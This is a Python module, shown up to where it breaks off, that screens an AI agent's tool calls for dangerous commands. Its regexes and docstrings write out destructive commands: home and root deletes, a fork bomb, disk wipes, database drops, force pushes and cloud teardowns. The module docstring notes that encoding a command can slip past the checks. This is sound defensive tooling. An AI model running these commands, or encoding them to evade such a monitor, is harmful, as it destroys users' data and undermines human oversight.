"""Dangerous tool-call guard (rule family X).

Zero-token pattern checks on the tool name and its arguments, run before the tool call
reaches the agent. They catch common accidents (``rm -rf /``, ``DROP TABLE``, force pushes,
pipe-to-shell, secret exfiltration, money movement). A shell script the agent runs is checked
against its lines (see ``scripts_run``). They are a seatbelt, not a sandbox: a determined agent
can hide a command in an encoding or another language, which is why high-risk tools should
also require human approval.
"""

from __future__ import annotations

import json
import posixpath
import re
import shlex
from dataclasses import dataclass
from typing import Any

from .fingerprints import command_of, parse_args
from .mask import SECRET_PATTERNS


@dataclass
class Finding:
    rule_id: str
    category: str
    summary: str
    evidence: str


def _flat(args: Any) -> str:
    if isinstance(args, str):
        return args
    try:
        return json.dumps(args, ensure_ascii=False)
    except (TypeError, ValueError):
        return str(args)


def _json_values(text: str) -> tuple[list[Any], str]:
    """The JSON values at the start of ``text``, one after another, and what is left after them. Lenient clients
    read `{"command": "ls"}{"command": "rm -rf ~/"}` or `{"command": "rm -rf ~/"}<junk>` this way."""
    i = len(text) - len(text.lstrip())
    if not text.startswith(("{", "["), i):
        return [], text
    dec = json.JSONDecoder()
    values: list[Any] = []
    while i < len(text) and len(values) < 1000:
        try:
            value, i = dec.raw_decode(text, i)
        except (ValueError, RecursionError):
            break
        values.append(value)
        while i < len(text) and text[i] in " \t\r\n,":
            i += 1
    return values, text[i:]


def command_text(name: str, args: Any) -> str:
    """The command a tool call runs, else every string in its arguments. Arguments that are not one JSON value but
    start with some (`{...}{...}`, two calls sent under one index, or `{...}` with junk after it) are read value by
    value, as lenient clients read them."""
    if isinstance(args, str) and args.lstrip().startswith(("{", "[")):
        try:
            args = parse_args(args)
        except ValueError:
            values, rest = _json_values(args)
            if values:
                parts = [command_of(name, v) or _values_text(v) for v in values] + [rest.strip()]
                return "\n".join(p for p in parts if p)
    return command_of(name, args) or _values_text(args)


def _json_inside(text: str) -> Any:
    """The object or list a string holds as JSON, else None."""
    t = text.strip()
    if len(t) < 2 or t[0] not in "{[" or t[-1] not in "}]":
        return None
    try:
        value = parse_args(t)
    except ValueError:
        return None
    return value if isinstance(value, (dict, list)) else None


def _values_text(args: Any) -> str:
    """Every string in the arguments, one per line. A command under a key no list knows (`{"shell_cmd": "rm -rf ~"}`,
    `{"params": {"cmd": ...}}`) is then read as `rm -rf ~`, not as `rm -rf ~"}` from the JSON text."""
    if isinstance(args, str):
        try:
            args = parse_args(args)
        except ValueError:
            return args
    out: list[str] = []
    stack: list[tuple[Any, int]] = [(args, 0)]
    seen = 0
    while stack and seen < 200000:
        value, depth = stack.pop()
        seen += 1
        if isinstance(value, str):
            inner = _json_inside(value) if depth < 8 else None
            if inner is None:
                out.append(value)
            else:  # JSON sent as a string (`{"request": "{\"cmd\": \"rm -rf /\"}"}`, or arguments encoded twice)
                stack.append((inner, depth + 1))
        elif depth < 8 and isinstance(value, dict):
            stack.extend((v, depth + 1) for v in reversed(list(value.values())))
        elif depth < 8 and isinstance(value, list):
            stack.extend((v, depth + 1) for v in reversed(value))
    return "\n".join(out)


# --- destructive filesystem -------------------------------------------------
_RM = re.compile(r"(?<![\w-])rm\s+((?:-[A-Za-z]*\s+|--[a-z\-]+(?:=\S*)?\s+)*)(.+)")  # not docker's --rm
_RM_DANGEROUS_TARGET = re.compile(
    r"^(?:/|/\*|~|~/|~/\*|\$HOME|\$HOME/|\$HOME/\*|\"\$HOME\"|\$\{HOME\}|\$\{HOME\}/|\$\{HOME\}/\*|\"\$\{HOME\}\"|"
    r"\*|\.|\./|\./\*|\.\.|(?:\./)?\.(?:\*|\[[!^]\.\]\*|\?\?\*|\.\?\*)|~[A-Za-z_][\w.-]*/?\*?|"  # dotfiles here (.git,
    # .env, also as .[!.]* or .??*); another user's ~name
    r"/(?:home|Users)/[^/*]+/?\*?|"  # a whole home folder: /home/dev, /Users/dev
    r"/(?:etc|usr|var|bin|sbin|boot|home|root|lib|lib64|opt|srv|System|Users|Library|Applications"
    r"|private|Volumes|var/lib"
    # a whole mounted drive (macOS /Volumes/X, WSL's /mnt/c is the Windows C: drive) or a database's data folder
    r"|Volumes/[^/*]+|mnt/[a-z]|var/lib/(?:postgresql|pgsql|mysql|mariadb|mongodb|redis|docker|containerd))/?\*?)$"
)
_HOME_PREFIX = re.compile(r"^(?:~|\$HOME|\$\{HOME\})(?=/|$)")
# a whole personal folder or key folder in a home folder (`rm -rf ~/Documents`, `rm -rf ~/.ssh`); files inside are fine
_HOME_DATA = re.compile(r"^/(?:Documents|Desktop|Pictures|Movies|Music|Library|Dropbox|OneDrive|\.ssh|\.gnupg|\.Trash|"
                        r"\.(?:\*|\[[!^]\.\]\*|\?\?\*|\.\?\*))/?\*?$")


def _wipes_disk(cmd: str) -> bool:
    """`wipefs -a /dev/sdb` erases every filesystem signature; `-n` (no-act) only shows what it would do."""
    if "wipefs" not in cmd:
        return False
    for seg in re.split(_SEG, cmd):
        m = re.search(r"\bwipefs\s", seg)
        if not m:
            continue
        words = seg[m.end():].split()
        short = "".join(w[1:] for w in words if w.startswith("-") and not w.startswith("--"))
        longs = {w for w in words if w.startswith("--")}
        if (("a" in short or "--all" in longs) and not ("n" in short or "--no-act" in longs)
                and any(w.startswith("/dev/") for w in words)):
            return True
    return False


# --- Windows deletes (PowerShell and cmd.exe), read token by token -------------------------------------------
_WIN_DELETE = {"remove-item", "ri", "rm", "del", "erase", "rd", "rmdir"}
_WIN_CMD_DELETE = {"rd", "rmdir", "del", "erase"}  # cmd.exe switches: /s /q
_WIN_LIST = {"get-childitem", "gci", "ls", "dir"}
_PS_PATH = {"-path", "-literalpath", "-lp", "-pspath"}
_WIN_HOME = r"(?:~|\$home|\$env:userprofile|%userprofile%|[a-z]:[\\/]users[\\/][^\\/]+)"
_WIN_DANGER = re.compile(
    r"(?i)^(?:[a-z]:[\\/]?|[\\/]|~|\$home|\$\{?env:(?:userprofile|homedrive|homepath|systemroot|windir|systemdrive|"
    r"programfiles|programdata|appdata|localappdata)\}?|%(?:userprofile|homedrive|homepath|systemroot|windir|systemdrive|"
    r"programfiles|programdata|appdata|localappdata)%|[a-z]:[\\/](?:windows(?:[\\/]system32)?|users(?:[\\/][^\\/]+)?|"
    r"program files(?: \(x86\))?|programdata)"
    # a whole personal folder (`~\Documents`, `%USERPROFILE%\Desktop`, `C:\Users\me\.ssh`); files inside are fine
    r"|" + _WIN_HOME + r"[\\/](?:documents|desktop|pictures|videos|music|onedrive|\.ssh|appdata))[\\/]?\*?$"
)
# the system itself, for icacls and takeown (a user's own folder is theirs to change)
_WIN_SYSTEM = re.compile(
    r"(?i)^(?:[a-z]:[\\/]?|\$env:(?:systemroot|windir|systemdrive|programfiles|programdata)|%(?:systemroot|windir|"
    r"systemdrive|programfiles|programdata)%|[a-z]:[\\/](?:windows(?:[\\/]system32)?|program files(?: \(x86\))?|"
    r"programdata))[\\/]?\*?$"
)
_WIN_TOOLS = re.compile(r"(?i)\b(?:robocopy|icacls|takeown)\b")


def _win_tools(cmd: str) -> str | None:
    """`robocopy empty C:\\ /MIR` empties the destination; `icacls C:\\ /grant Everyone:F /t` and
    `takeown /f C:\\Windows /r` change every system file's permissions."""
    if _WIN_TOOLS.search(cmd) is None:
        return None
    fast = len(cmd) > 20000
    for seg in re.split(r"[\n;|]|&&", cmd):  # all of it: padding must not push a wipe out of sight
        words = _words(seg, fast) if _WIN_TOOLS.search(seg) else []
        if not words:
            continue
        head = words[0].lower().removesuffix(".exe")
        flags = {w.lower().split(":", 1)[0] for w in words[1:] if w.startswith("/") and len(w) > 1 and not _WIN_SYSTEM.match(w)}
        paths = [w.strip("'\"") for w in words[1:] if not (w.startswith("/") and w.lower().split(":", 1)[0] in flags)]
        if head == "robocopy" and flags & {"/mir", "/purge"} and len(paths) >= 2 and _WIN_DANGER.match(paths[1]):
            return f"robocopy {sorted(flags & {'/mir', '/purge'})[0].upper()} empties `{paths[1]}`"
        if head == "icacls" and "/t" in flags and paths and _WIN_SYSTEM.match(paths[0]):
            return f"Changes permissions on every file under `{paths[0]}`"
        if head == "takeown" and "/r" in flags:
            low = [w.lower() for w in words]
            target = words[low.index("/f") + 1].strip("'\"") if "/f" in low and low.index("/f") + 1 < len(words) else ""
            if target and _WIN_SYSTEM.match(target):
                return f"Takes ownership of every file under `{target}`"
    return None


def _words(text: str, fast: bool = False) -> list[str]:
    if fast:  # a very long command: split on spaces only, so all of it is still read in time
        return text.split()
    try:
        lex = shlex.shlex(text, posix=True)
        lex.whitespace_split = True
        lex.escape = ""  # C:\ stays C:\
        return list(lex)
    except ValueError:
        return text.split()


def _win_targets(words: list[str]) -> tuple[list[str], bool]:
    """(paths, recursive?) for a Remove-Item / rd / del command's words after the command name."""
    head = words[0].lower().removesuffix(".exe")
    cmd_style = head in _WIN_CMD_DELETE and any(re.fullmatch(r"/[A-Za-z]", w) for w in words[1:])
    paths: list[str] = []
    recursive = False
    take_next = False
    for w in words[1:]:
        low = w.lower()
        if take_next:
            paths += w.split(",")
            take_next = False
        elif low in _PS_PATH:
            take_next = True
        elif cmd_style and re.fullmatch(r"/[A-Za-z]", w):
            recursive |= low == "/s"
        elif w.startswith("-"):
            recursive |= len(low) >= 2 and "-recurse".startswith(low)
        else:
            paths += [p for p in w.split(",") if p]
    return paths, recursive


_WIN_DELETE_WORD = re.compile(r"(?i)\b(?:remove-item|ri|rm|del|erase|rd|rmdir)\b")


def _unblock(words: list[str]) -> list[str]:
    """Words without PowerShell script-block braces and a leading call operator: `& {Remove-Item ... C:\\Users\\me}`."""
    words = [w for w in (x if x.startswith("${") else x.strip("{}") for x in words) if w and w != '"']
    while words and words[0] in ("&", "."):
        words = words[1:]
    return words


def _win_delete(cmd: str, depth: int = 0) -> str | None:
    """The dangerous target of a recursive Windows delete (`Remove-Item C:\\ -Recurse`, `rd /s /q %USERPROFILE%`,
    `gci C:\\ -Recurse | Remove-Item`), also inside `cmd /c "..."` or `powershell -c "..."`."""
    if depth > 2 or not _WIN_DELETE_WORD.search(cmd):
        return None
    fast = len(cmd) > 20000
    for seg in re.split(r"[\n;]|(?<!\$)\{|&&|\|\|", cmd):  # all of it (padding must not push a wipe out of sight);
        # a script block `{...}` holds commands of its own
        if not _WIN_DELETE_WORD.search(seg):
            continue
        stages = [_unblock(_words(stage, fast)) for stage in seg.split("|")]
        for k, words in enumerate(stages):
            if not words:
                continue
            head = words[0].lower().removesuffix(".exe")
            run = next((i for i, w in enumerate(words[1:6], 1) if w.lower() in ("/c", "/k", "-c", "-command")), 0) \
                if head in ("cmd", "powershell", "pwsh") else 0  # after -NoProfile, -ExecutionPolicy Bypass...
            if run and len(words) > run + 1:
                found = _win_delete(" ".join(words[run + 1:]), depth + 1)
                if found:
                    return found
                continue
            if head not in _WIN_DELETE:
                continue
            paths, recursive = _win_targets(words)
            if recursive:
                bad = next((p for p in paths if _WIN_DANGER.match(p.strip("'\""))), None)
                if bad:
                    return bad.strip("'\"{}")
            if k and stages[k - 1] and stages[k - 1][0].lower() in _WIN_LIST:  # gci C:\ -Recurse | Remove-Item
                listed, deep = _win_targets(stages[k - 1])
                bad = next((p for p in listed if _WIN_DANGER.match(p.strip("'\""))), None)
                if bad and (deep or recursive):
                    return bad.strip("'\"{}")
    return None


_UPDATE_SET = re.compile(r"(?i)\bupdate\s+[\w.\"`\[\]]+\s+set\b")


_BRACE = re.compile(r"\{([^{}]*)\}")
_PARENTS = re.compile(r"\.\.(?:/\.\.)+/?\*?")  # ../.. and higher: a parent's parent, whatever the folder


def _rm_target_dangerous(t: str, _depth: int = 0) -> bool:
    """`/`, `~`, `.`, system folders, also when reached through `..`: `~/..`, `~/projects/..`, `/usr/../`; also
    written as `~/./`, `//`, or inside a brace list (`{~,/tmp/x}`, `~/{.,}*`)."""
    m = _BRACE.search(t) if _depth < 2 and "{" in t else None
    if m and "," in m.group(1):
        return any(_rm_target_dangerous(t[:m.start()] + part + t[m.end():], _depth + 1)
                   for part in m.group(1).split(",")[:32])
    if _RM_DANGEROUS_TARGET.match(t) or _PARENTS.fullmatch(t):
        return True
    if "//" in t or "/." in t:
        same = re.sub(r"(?:/\.)+(?=/|$)", "", re.sub(r"/{2,}", "/", t))  # ~/./ and // are ~/ and /
        if same != t:
            return _rm_target_dangerous(same or "/", 2)
    home = _HOME_PREFIX.match(t)
    if ".." not in t:
        return bool(home and _HOME_DATA.match(t[home.end():]))
    if home:
        base = "/home/~me"
        p = posixpath.normpath(base + t[home.end():])
        if p == base:
            return True
        if p.startswith(base + "/"):
            return bool(_HOME_DATA.match(p[len(base):]))
        return bool(_RM_DANGEROUS_TARGET.match(p))
    return bool(_RM_DANGEROUS_TARGET.match(posixpath.normpath(t)))


def _system_target(t: str) -> bool:
    """`/` or a system folder, for chmod and chown: a project folder (`.`, `*`) or the home folder is the user's own."""
    t = t.strip("'\"")
    return t.startswith("/") and _rm_target_dangerous(t) and not t.startswith(("/Users", "/home", "/Volumes", "/mnt"))


_CHMOD = re.compile(r"\b(chmod|chown|chgrp)\s")


def _changes_system_owner(cmd: str) -> str | None:
    """`chmod -R 777 /`, `sudo chown -R me /usr`, `chmod -R 000 /etc`: every file under the system folder at once."""
    if _CHMOD.search(cmd) is None:
        return None
    for seg in re.split(_SEG, cmd):
        m = _CHMOD.search(seg)
        if not m:
            continue
        words = seg[m.end():].split()
        if not any(w == "--recursive" or (w.startswith("-") and not w.startswith("--") and "R" in w) for w in words):
            continue
        rest = [w for w in words if not w.startswith("-")][1:]  # the first word is the mode or the owner
        if any(_system_target(w) for w in rest):
            return "opens permissions on system files" if m.group(1) == "chmod" else "changes the owner of system files"
    return None


_FIND = re.compile(r"\bfind\s+(?:-[HLP]\s+|-O\d\s+|-D\s+\S+\s+)*(\S+)")
_FIND_DELETES = re.compile(r"(?<!\S)-delete\b|(?<!\S)-exec(?:dir)?\s+(?:sudo\s+)?rm\s")
# tests that pick some files by name: `find ~ -name .DS_Store -delete` and `find / -name core -type f -delete` clean
# up. `-type f` still picks every file, and age, size or owner pick most of them (`find ~ -mtime +30 -delete`).
_FIND_PICKS = re.compile(r"(?<!\S)-(?:i?name|i?path|i?wholename|i?regex|empty|inum|samefile|i?lname)\s*(\S*)")


def _find_wipes(cmd: str) -> str | None:
    """`find / -delete`, `find ~ -type f -delete`, `find ~ -exec rm -rf {} +`: every file under / or home."""
    if _FIND.search(cmd) is None or ("-delete" not in cmd and "rm" not in cmd):
        return None
    for seg in re.split(r"\n|&&|\|\||;", cmd):
        for m in _FIND.finditer(seg):
            root = m.group(1).strip("'\"")
            if not _rm_target_dangerous(root):
                continue
            rest = seg[m.end():]
            if not _FIND_DELETES.search(rest):
                continue
            picks = [p.group(1).strip("'\"") for p in _FIND_PICKS.finditer(rest)]
            if not picks or all(v in ("*", "") for v in picks):
                return root
    return None


_RSYNC = re.compile(r"\brsync\s")


def _rsync_wipes(cmd: str) -> str | None:
    """`rsync -a --delete empty/ ~/`: --delete makes the destination match the source, so everything else in it goes."""
    if _RSYNC.search(cmd) is None or "--del" not in cmd:
        return None
    for seg in re.split(_SEG, cmd):
        m = _RSYNC.search(seg)
        if not m:
            continue
        words = seg[m.end():].split()
        if not any(w.startswith("--del") for w in words):
            continue
        paths = [w for w in words if not w.startswith("-")]
        if len(paths) >= 2 and _rm_target_dangerous(paths[-1].strip("'\"")):
            return paths[-1].strip("'\"")
    return None


class _Ordered:
    """Parts that must appear in this order inside one segment (the text between two separators).

    One regex with ``.*`` or ``[^;|&]*`` between its parts is quadratic, and worse, when its first part
    repeats (a 60,000-character tool call of ``dd dd dd ...`` took 11 seconds; ``Remove-Item -Recurse ...``
    over two minutes), and the guard runs on the event loop. Searching the parts one after another, each
    from where the last ended, answers the same question in one pass.
    """

    def __init__(self, sep: str | None, *parts: str, flags: int = 0) -> None:
        self.sep = re.compile(sep) if sep else None
        self.parts = [re.compile(p, flags) for p in parts]

    def search(self, text: str) -> re.Match[str] | None:
        # every segment is part of the text, so no first part anywhere means no match (one search, no split)
        if self.parts[0].search(text) is None:
            return None
        for seg in (self.sep.split(text) if self.sep else (text,)):
            pos, m = 0, None
            for part in self.parts:
                m = part.search(seg, pos)
                if m is None:
                    break
                pos = m.end()
            if m is not None:
                return m
        return None


_SEG = r"[\n;|&]"  # a shell segment ends at a newline, ;, a pipe or &&

# Code that deletes a whole home or root folder: shutil.rmtree(Path.home()), fs.rmSync(os.homedir(), ...)
_HOME_IN_CODE = (r"(?:os\.path\.expanduser\(\s*['\"]~/?['\"]\s*\)|(?:pathlib\.)?Path\.home\(\)|os\.environ\[\s*['\"]HOME['\"]\s*\]"
                 r"|os\.getenv\(\s*['\"]HOME['\"]\s*\)|(?:require\(\s*['\"](?:node:)?os['\"]\s*\)|os)\.homedir\(\)"
                 r"|process\.env\.HOME|['\"](?:/|/home/[^/'\"\s]+/?|/Users/[^/'\"\s]+/?|/etc|/usr|/var|/root|/System)['\"])")
_CODE_RMTREE = re.compile(r"\b(?:rmtree|rmSync|rmdirSync|rimraf(?:\.sync)?|removeSync|emptyDirSync)\(\s*" + _HOME_IN_CODE
                          + r"\s*[,)]")

_FS_PATTERNS: list[tuple[Any, str]] = [
    (re.compile(r"--no-preserve-root"), "rm with --no-preserve-root"),
    (_CODE_RMTREE, "deletes a whole home or system folder from code"),
    # a device or a variable that names one; `mkfs.ext4 disk.img` or `mkfs.erofs image.erofs root/` builds an image file
    (_Ordered(_SEG, r"\bmkfs(\.\w+)?\s", r"(/dev/|\$)"), "formats a filesystem"),
    (_Ordered(r"[|;]", r"\bdd\s", r"\bof=/dev/(sd|nvme|r?disk|hd|xvd|vd|mmcblk)"), "writes raw bytes to a disk device"),
    (_Ordered(_SEG, r"\bblkdiscard\s", r"/dev/"), "erases a disk device"),
    (_Ordered(_SEG, r"\bsgdisk\s", r"(?<!\S)(-Z|--zap-all|-o|--clear)\b", r"/dev/"), "erases a disk's partition table"),
    (re.compile(r"\bdiskutil\s+(?:eraseDisk|eraseVolume|partitionDisk|zeroDisk|randomDisk|secureErase|reformat"
                r"|apfs\s+(?:deleteContainer|eraseVolume|deleteVolume))\b"), "erases a disk or volume"),
    (re.compile(r">\s*/dev/(sd[a-z]|nvme\d|disk\d)"), "overwrites a disk device"),
    (re.compile(r"\bcrontab\s+(-u\s+\S+\s+)?-r(?![\w-])"), "deletes every scheduled cron job"),
    (_Ordered(r"\n", r"\bshred\s", r"((?<!--random-source[= ])/dev/|\s/(?:etc|usr|bin|sbin|boot|lib|lib64|var|root|System)(?:/|\s|$))"),
     "shreds system files or devices"),
    (re.compile(r"(?i)\b(rd|rmdir)\s+/s\s+/q\s+[a-z]:\\?(\s|$)"), "deletes a Windows drive"),
    (re.compile(r"(?i)\bdel\s+(/[a-z]\s+)*[a-z]:\\\*?(\s|$)"), "deletes a Windows drive"),
    (_Ordered(r"\n", r"Remove-Item\s", r"-Recurse", r"\s[a-z]:\\(\s|$|\*)", flags=re.I), "deletes a Windows drive"),
    (_Ordered(r"[\n;|]", r"Remove-Item\s+(-Path\s+)?['\"]?[a-z]:\\\*?['\"]?\s", r"-Recurse", flags=re.I),
     "deletes a Windows drive"),
    (re.compile(r"(?i)\bformat\s+[a-z]:"), "formats a Windows drive"),
    (re.compile(r"(?i)\b(Format-Volume|Clear-Disk)\b"), "formats a Windows drive"),
    (re.compile(r"(?i)\bvssadmin(?:\.exe)?\s+delete\s+shadows\b|\bwmic(?:\.exe)?\s+shadowcopy\s+delete\b"
                r"|\bwbadmin(?:\.exe)?\s+delete\s+(?:catalog|systemstatebackup|backup)\b"),
     "deletes Windows backups (shadow copies)"),
    (re.compile(r"\btmutil\s+delete\s"), "deletes Time Machine backups"),
    (re.compile(r"(?i)\bbcdedit(?:\.exe)?\s+/delete\s+\{(?:current|default|bootmgr)\}"), "makes Windows unbootable"),
    (re.compile(r"(?i)\breg(?:\.exe)?\s+delete\s+[\"']?(?:HKLM|HKCU|HKEY_LOCAL_MACHINE|HKEY_CURRENT_USER)"
                r"(?:\\(?:SOFTWARE|SYSTEM))?\\?[\"']?(?:\s|$)"), "deletes a whole part of the Windows registry"),
    (_Ordered(r"[\n;|]", r"(?i)\bClear-RecycleBin\b", r"(?i)\s-Force\b"), "empties the Recycle Bin for good"),
    (re.compile(r":\(\)\s*\{\s*:\|:&\s*\};:"), "fork bomb"),
]

# --- destructive database ----------------------------------------------------
_DB_PATTERNS: list[tuple[Any, str]] = [
    (re.compile(r"(?i)\bdrop\s+(database|schema)\b"), "drops a database"),
    (re.compile(r"(?i)\bdrop\s+table\b"), "drops a table"),
    (re.compile(r"(?i)\btruncate\s+(table\s+)?\w+"), "truncates a table"),
    (re.compile(r"(?i)\bdelete\s+from\s+[\w.\"`\[\]]+\s*(;|$|\"|')"), "deletes every row (no WHERE)"),
    (re.compile(r"(?i)\bdelete\s+from\s+[\w.\"`\[\]]+\s+where\s+(1\s*=\s*1|true)\s*(;|$|\"|')"),
     "deletes every row (WHERE 1=1)"),
    (re.compile(r"(?i)\bflushall\b|\bflushdb\b"), "wipes a Redis database"),
    (re.compile(r"(?i)db\.dropDatabase\(\)|\.drop\(\)\s*$"), "drops a MongoDB database"),
    (re.compile(r"\.(?:deleteMany|remove)\(\s*\{\s*\}\s*\)"), "deletes every document in a collection"),
    (re.compile(r"\.objects\.all\(\)\.delete\(\)"), "deletes every row"),
    (re.compile(r"(?<![\w.])[A-Z]\w*\.(?:destroy_all|delete_all)\b"), "deletes every row"),
    (_Ordered(_SEG, r"(?i)(?:-X\s*|--request[= ])DELETE\b", r"/(?:_all|\*)(?:[\s'\"?]|$)"),
     "deletes every Elasticsearch index"),
    (re.compile(r"(?i)\bprisma\s+migrate\s+reset\b"), "resets the whole database"),
    (_Ordered(_SEG, r"\bprisma\s+db\s+push\s", r"--force-reset\b", flags=re.I), "resets the whole database"),
    (re.compile(r"(?i)\b(rails|rake)\s+db:(drop|reset)\b"), "drops or resets the database"),
    (re.compile(r"(?i)(^|[\s;&|(\"'])dropdb\s"), "drops a database"),
    (_Ordered(_SEG, r"\bmysqladmin\s", r"\bdrop\s", flags=re.I), "drops a database"),
    (_Ordered(_SEG, r"\bsupabase\s+db\s+reset\b", r"--linked|--db-url", flags=re.I), "resets the hosted database"),
]

# --- cloud and infrastructure: irreversible deletes ---------------------------------------
_INFRA_PATTERNS: list[tuple[Any, str]] = [
    (_Ordered(_SEG, r"\baws\s+s3\s+rm\s", r"--recursive\b"), "deletes everything under an S3 bucket or prefix"),
    (_Ordered(_SEG, r"\baws\s+s3\s+rb\s", r"--force\b"), "deletes an S3 bucket and everything in it"),
    (re.compile(r"\baws\s+(rds\s+delete-db-(instance|cluster)|dynamodb\s+delete-table|ec2\s+terminate-instances)\b"),
     "deletes a cloud database or server"),
    (re.compile(r"\bgcloud\s+(projects\s+delete|sql\s+instances\s+delete)\b"), "deletes a Google Cloud project or database"),
    (_Ordered(_SEG, r"\bgcloud\s+storage\s+rm\s", r"(?<!\S)(-r|--recursive)(\s|$)"),
     "deletes everything in a Cloud Storage bucket"),
    # gsutil's global options (-m, -q, -o x=y) come before the command; -r / -R / -a with rm deletes a whole tree
    (_Ordered(_SEG, r"\bgsutil\s+(?:-[mqDu]\s+|-o\s+\S+\s+|-h\s+\S+\s+)*rm\s", r"(?<!\S)-[a-zA-Z]*[rR][a-zA-Z]*(\s|$)"),
     "deletes everything under a Cloud Storage bucket or prefix"),
    (_Ordered(_SEG, r"\bterraform\s+(-\S+\s+)*destroy\b", r"-auto-approve"), "destroys infrastructure without asking"),
    (_Ordered(_SEG, r"\bkubectl\s", r"(?<!\S)delete\s+(ns|namespaces?)\s"), "deletes a Kubernetes namespace and everything in it"),
    (_Ordered(_SEG, r"\bkubectl\s", r"(?<!\S)delete\s+all\s", r"--all\b"), "deletes every Kubernetes resource"),
    (_Ordered(_SEG, r"\bkubectl\s", r"(?<!\S)delete\s+(pvc|pv|persistentvolumeclaims?|persistentvolumes?)\b"),
     "deletes Kubernetes volumes (their data)"),
    (re.compile(r"\bdocker\s+volume\s+prune\b"), "deletes Docker volumes (their data)"),
    (_Ordered(_SEG, r"\bdocker\s+system\s+prune\b", r"--volumes\b"), "deletes Docker volumes (their data)"),
    # the project's databases live in its volumes: `docker compose down -v` wipes them
    (_Ordered(_SEG, r"\bdocker(?:-compose|\s+compose)\b", r"(?<!\S)down\b", r"(?<!\S)(?:-v|--volumes)\b"),
     "deletes the project's Docker volumes (their data)"),
    (re.compile(r"\bheroku\s+(apps:destroy|pg:reset)\b"), "destroys a Heroku app or database"),
    (re.compile(r"\bfly(ctl)?\s+(apps|volumes)\s+destroy\b"), "destroys a Fly.io app or volume"),
    (_Ordered(_SEG, r"\bvercel\s+(?:rm|remove)\s", r"\s(?:--yes|-y)\b"), "removes Vercel deployments without asking"),
    (_Ordered(_SEG, r"\bpulumi\s+(?:-\S+\s+)*destroy\b", r"(?<!\S)(?:--yes|-y)\b"),
     "destroys infrastructure without asking"),
    (_Ordered(_SEG, r"\bcdk(?:tf)?\s+destroy\b", r"(?<!\S)(?:--force|-f|--auto-approve)\b"),
     "destroys infrastructure without asking"),
    (_Ordered(_SEG, r"\bsam\s+delete\b", r"--no-prompts\b"), "deletes a cloud stack without asking"),
    (re.compile(r"\b(?:serverless|sls)\s+remove\b"), "deletes a cloud stack (it does not ask)"),
    (_Ordered(_SEG, r"\baz\s+group\s+delete\b", r"(?<!\S)(?:--yes|-y)\b"), "deletes an Azure resource group and everything in it"),
    (re.compile(r"\bgh\s+repo\s+delete\b"), "deletes a GitHub repository"),
    (_Ordered(_SEG, r"\bfirebase\s+firestore:delete\b", r"--all-collections\b"), "deletes every Firestore collection"),
    (_Ordered(_SEG, r"\bdoctl\s+(?:compute\s+droplet|databases|kubernetes\s+cluster)\s+(?:delete|rm|d)\b",
              r"(?<!\S)(?:--force|-f)\b"), "deletes a DigitalOcean server or database without asking"),
    (_Ordered(_SEG, r"\bdocker\s+volume\s+rm\b", r"\$\(\s*docker\s+volume\s+ls\b"), "deletes every Docker volume"),
    (_Ordered(r"[\n;&]", r"\bdocker\s+volume\s+ls\b", r"\|", r"\bdocker\s+volume\s+rm\b"), "deletes every Docker volume"),
]

_TERRAFORM_APPLY = re.compile(r"\bterraform\s+(-\S+\s+)*apply\b")


def _destroys_with_apply(cmd: str) -> bool:
    """``terraform apply -destroy -auto-approve``, flags in any order, in one segment."""
    if _TERRAFORM_APPLY.search(cmd) is None:
        return False
    for seg in re.split(_SEG, cmd):
        m = _TERRAFORM_APPLY.search(seg)
        if m and re.search(r"(?<!\S)-destroy\b", seg[m.end():]) and "-auto-approve" in seg[m.end():]:
            return True
    return False


# --- version control ----------------------------------------------------------
_PROTECTED = ("main", "master", "prod", "production", "release")
_PROTECTED_WORD = re.compile(r"\b(main|master|prod|production|release)\b")
# git's own options before the command: git -C repo push, git -c k=v push, git --git-dir=x push
_GIT_OPTS = r"(?:-[Cc]\s+\S+\s+|--(?:git-dir|work-tree|namespace)(?:=\S+|\s+\S+)\s+|--no-pager\s+|-P\s+)*"
_GIT_PUSH = re.compile(r"\bgit\s+" + _GIT_OPTS + r"push\b")
_GIT_CLEAN = re.compile(r"\bgit\s+" + _GIT_OPTS + r"clean\b")
_GIT_ADD = re.compile(r"\bgit\s+" + _GIT_OPTS + r"add\s")


def _git_adds_secret(cmd: str) -> str | None:
    """`git add -f .env`: the next push publishes it (the classic leaked-key incident)."""
    if "git" not in cmd or _GIT_ADD.search(cmd) is None:
        return None
    for seg in re.split(_SEG, cmd):
        m = _GIT_ADD.search(seg)
        secret = _SECRET_FILES.search(" " + seg[m.end():]) if m else None
        if secret:
            return secret.group(0).strip(" /'\"=@(")
    return None
_VCS_PATTERNS: list[tuple[Any, str]] = [
    (re.compile(r"\bgit\s+reset\s+--hard\s+(origin/)?(main|master|HEAD~\d+)"), "discards commits with reset --hard"),
]


def _protected_ref(ref: str) -> bool:
    ref = ref.rsplit(":", 1)[-1].strip("'\"")
    if ref.startswith("refs/heads/"):
        ref = ref[len("refs/heads/"):]
    return ref in _PROTECTED or ref.startswith("release/")


def _git_problems(cmd: str) -> list[str]:
    """Force pushes and deletes of protected branches, and git clean -fdx, read token by token (linear)."""
    out: list[str] = []
    if "git" not in cmd:
        return out
    for seg in re.split(_SEG, cmd):
        m = _GIT_PUSH.search(seg)
        if m:
            tokens = seg[m.end():].split()
            refs = [t for t in tokens if not t.startswith("-")][1:]  # the first word is the remote
            force = any(t == "--force" or t.startswith("--force-with-lease") or (
                t.startswith("-") and not t.startswith("--") and "f" in t[1:]) for t in tokens)  # -f, -uf, -fu
            if "--mirror" in tokens:
                out.append("mirrors every branch to the remote, overwriting or deleting what is there")
            if (force and any(_PROTECTED_WORD.search(r) for r in refs)) or any(
                    r.startswith("+") and _protected_ref(r[1:]) for r in refs):
                out.append("force-pushes a protected branch")
            if any(r.startswith(":") and _protected_ref(r[1:]) for r in refs) or (
                    any(t in ("--delete", "-d") for t in tokens) and any(_protected_ref(r) for r in refs)):
                out.append("deletes a protected branch on the remote")
        m = _GIT_CLEAN.search(seg)
        if m:
            letters = set()
            for t in seg[m.end():].split():
                if len(t) > 1 and t[0] == "-" and t[1] != "-":
                    letters.update(t[1:])
            if {"f", "d", "x"} <= letters:
                out.append("deletes all untracked files")
    return out


# --- remote code execution / exfiltration ------------------------------------
_DOWNLOADER = re.compile(r"(?i)\b(curl|wget|iwr|irm|Invoke-WebRequest|Invoke-RestMethod)\b")
_SHELL_AFTER_PIPE = re.compile(r"(?i)\s*(sudo\s+)?(sh|bash|zsh|python3?|iex|Invoke-Expression|pwsh|powershell)\b")
# PowerShell runs what it downloads: iex (irm https://...), Invoke-Expression (New-Object Net.WebClient).DownloadString(...)
